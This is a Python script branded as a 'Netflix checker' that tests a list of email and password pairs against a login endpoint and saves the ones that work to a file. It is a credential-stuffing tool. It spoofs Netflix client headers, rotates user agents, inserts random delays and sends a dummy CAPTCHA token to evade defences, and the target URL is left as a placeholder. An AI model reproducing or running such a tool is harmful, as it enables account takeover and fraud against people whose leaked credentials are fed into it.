import os
import requests
import time
import random

G = '\033[92m'  # Green
R = '\033[91m'  # Red
Y = '\033[93m'  # Yellow
C = '\033[96m'  # Cyan
W = '\033[0m'   # Reset


logo = f"""{C}
 ╭╮╭╮╭┳━━━┳━━━┳━━━┳━━━╮
 ┃┃┃┃┃┃╭━╮┃╭━╮┣╮╭╮┃╭━━╯
 ┃┃┃┃┃┃┃╱┃┃┃╱┃┃┃┃┃┃╰━━╮
 ┃╰╯╰╯┃┃╱┃┃┃╱┃┃┃┃┃┃╭━━╯
 ╰╮╭╮╭┫╰━╯┃╰━╯┣╯╰╯┃╰━━╮
 ╱╰╯╰╯╰━━━┻━━━┻━━━┻━━━╯
   ╔══════════════════════╗
   ║\033[92mTOOLS   \033[91m=> \033[93mNETFLIX CHECKER   
   ║\033[92mAUTHOR  \033[91m=> \033[93m𝗪𝗢𝗢𝗗𝗘      
   ║\033[92mCHANNEL \033[91m=> \033[93m𝗡𝗢_𝗕𝗥𝗔𝗞                
   ╚══════════════════════╝
{W}"""

print(logo)

print("\033[96mENTER \033[93mFILE \033[92mPATH")
file_path = input(f"{Y}     ►►►{W}").strip()

if not os.path.exists(file_path):
    print(f"{R}[!] File not found!{W}")
    exit()

with open(file_path, "r", encoding="utf-8") as f:
    accounts = [line.strip() for line in f if line.strip()]

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
]

total = len(accounts)
ok, cp = 0, 0

for i, acc in enumerate(accounts, start=1):
    try:
        email, password = acc.split("|")
    except:
        continue

    print(f"{C}[{i}/{total}] Checking: {email}{W}")

    
    ua = random.choice(user_agents)

   
    headers = {
    'authority': 'web.prod.cloud.netflix.com',
    'accept': '*/*',
    'accept-language': 'ar-IQ',
    'content-type': 'application/json',
    'origin': 'https://www.netflix.com',
    'referer': 'https://www.netflix.com/',
    'sec-ch-ua': '"Not A(Brand";v="8", "Chromium";v="132"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Mobile Safari/537.36',
    'x-netflix.context.app-version': 'v3fbdc970',
    'x-netflix.context.form-factor': 'phone',
    'x-netflix.context.hawkins-version': '5.2.0',
    'x-netflix.context.is-inapp-browser': 'false',
    'x-netflix.context.locales': 'ar-iq',
    'x-netflix.context.operation-name': 'CLCSScreenUpdate',
    'x-netflix.context.ui-flavor': 'akira',
    'x-netflix.request.attempt': '1',
    'x-netflix.request.clcs.bucket': 'high',
    'x-netflix.request.client.context': '{"appstate":"foreground"}',
    'x-netflix.request.id': 'e6a877c58a9f4d179b3014f48b97abd3',
    'x-netflix.request.originating.url': 'https://www.netflix.com/iq/login',
    'x-netflix.request.toplevel.uuid': '8110e379-fb3c-4f51-8818-63cc228a12ba',
}

    
    json_data = {
        "operationName": "CLCSScreenUpdate",
        "variables": {
            "inputFields": [
                {"name": "userLoginId", "value": {"stringValue": email}},
                {"name": "password", "value": {"stringValue": password}}
            ],
            "serverState": {
                "stringValue": '{"flowSessionId":"ea51ab06-e68b-4093-b550-92b84cb4a26c","clcsSessionId":"6dd7a014-7e53-4222-b9fc-545cd9d6cc0b"}'
            },
            "serverScreenUpdate": {
                "stringValue": '{"update":{"screen":"acs.core.login.LoginScreen","contextData":{"referrerRenditionId":"ar-IQ-AR:KCBojxzPSpShJicMkFYj-Q"}}}'
            },
            "recaptchaResponseToken": {
                "stringValue": "03AFcWeA7YcM0000000000000000000000000000"
            },
            "recaptchaResponseTime": {"doubleValue": 5.43},
            "format": "HTML",
            "imageFormat": "PNG",
            "locale": "ar-IQ",
            "countryCode": "IQ",
            "countryIsoCode": "IRQ"
        }
    }

    try:
        response = requests.post("https://example.com/graphql",headers=headers, json=json_data)

        if "success" in response.text.lower():
            ok += 1
            print(f"{G}✅ OK: {email} | {password}{W}")
            with open("valid.txt", "a", encoding="utf-8") as save:
                save.write(f"{email}|{password}\n")
        else:
            cp += 1
            print(f"{R}❌ CP: {email}{W}")

    except Exception as e:
        print(f"{R}[!] Error: {e}{W}")
        cp += 1

   
    print(f"{Y}--> Stats: OK={ok} | CP={cp}{W}\n")

   
    delay = random.uniform(1.5, 3.5)
    time.sleep(delay)



